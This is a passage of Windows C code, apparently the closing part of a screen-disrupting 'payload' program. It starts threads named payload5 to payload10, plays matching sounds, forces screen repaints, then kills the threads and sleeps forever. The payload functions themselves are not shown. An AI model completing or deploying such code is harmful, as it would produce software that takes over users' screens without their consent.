        HANDLE thread5or2 = CreateThread(0, 0, payload5or1, 0, 0, 0);
        sound5();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread5or1, 0);
        CloseHandle(thread5or1);
        TerminateThread(thread5or2, 0);
        CloseHandle(thread5or2);
        HANDLE thread6or1 = CreateThread(0, 0, payload6, 0, 0, 0);
        HANDLE thread6or2 = CreateThread(0, 0, payload6or1, 0, 0, 0);
        sound6();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread6or1, 0);
        CloseHandle(thread6or1);
        TerminateThread(thread6or2, 0);
        CloseHandle(thread6or2);
        HANDLE thread7or1 = CreateThread(0, 0, payload7, 0, 0, 0);
        HANDLE thread7or2 = CreateThread(0, 0, payload7or1, 0, 0, 0);
        sound7();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread7or1, 0);
        CloseHandle(thread7or1);
        TerminateThread(thread7or2, 0);
        CloseHandle(thread7or2);
        HANDLE thread8or1 = CreateThread(0, 0, payload8, 0, 0, 0);
        HANDLE thread8or2 = CreateThread(0, 0, payload8or1, 0, 0, 0);
        sound8();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread8or1, 0);
        CloseHandle(thread8or1);
        TerminateThread(thread8or2, 0);
        CloseHandle(thread8or2);
        HANDLE thread9or1 = CreateThread(0, 0, payload9, 0, 0, 0);
        HANDLE thread9or2 = CreateThread(0, 0, payload9or1, 0, 0, 0);
        HANDLE thread9or3 = CreateThread(0, 0, payload9or2, 0, 0, 0);
        HANDLE thread9or4 = CreateThread(0, 0, payload9or3, 0, 0, 0);
        sound9();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread9or1, 0);
        CloseHandle(thread9or1);
        TerminateThread(thread9or2, 0);
        CloseHandle(thread9or2);
        TerminateThread(thread9or3, 0);
        CloseHandle(thread9or3);
        TerminateThread(thread9or4, 0);
        CloseHandle(thread9or4);
        HANDLE thread10or1 = CreateThread(0, 0, payload10, 0, 0, 0);
        HANDLE thread10or2 = CreateThread(0, 0, payload10or1, 0, 0, 0);
        sound10();
        InvalidateRect(0, 0, NULL);
        TerminateThread(thread10or1, 0);
        CloseHandle(thread10or1);
        TerminateThread(thread10or2, 0);
        CloseHandle(thread10or2);
        TerminateThread(threadPOST, 0);
        CloseHandle(threadPOST);
        Sleep(-1);
    }
}